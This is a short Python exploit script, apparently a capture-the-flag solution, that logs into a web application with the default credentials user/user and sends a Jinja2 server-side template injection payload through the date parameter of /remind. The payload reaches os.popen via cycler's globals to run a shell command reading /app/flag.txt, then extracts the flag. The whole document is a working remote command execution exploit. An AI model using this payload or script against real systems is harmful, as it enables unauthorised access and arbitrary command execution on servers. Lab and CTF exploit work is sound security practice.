# Jinja2 SSTI in GET /remind?date= after login with the default user/user
import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
op.open(base + '/login', urllib.parse.urlencode({'username': 'user', 'password': 'user'}).encode()).read()
p = "{{ cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read() }}"
body = op.open(base + '/remind?date=' + urllib.parse.quote(p)).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:400])
print(m.group(0))
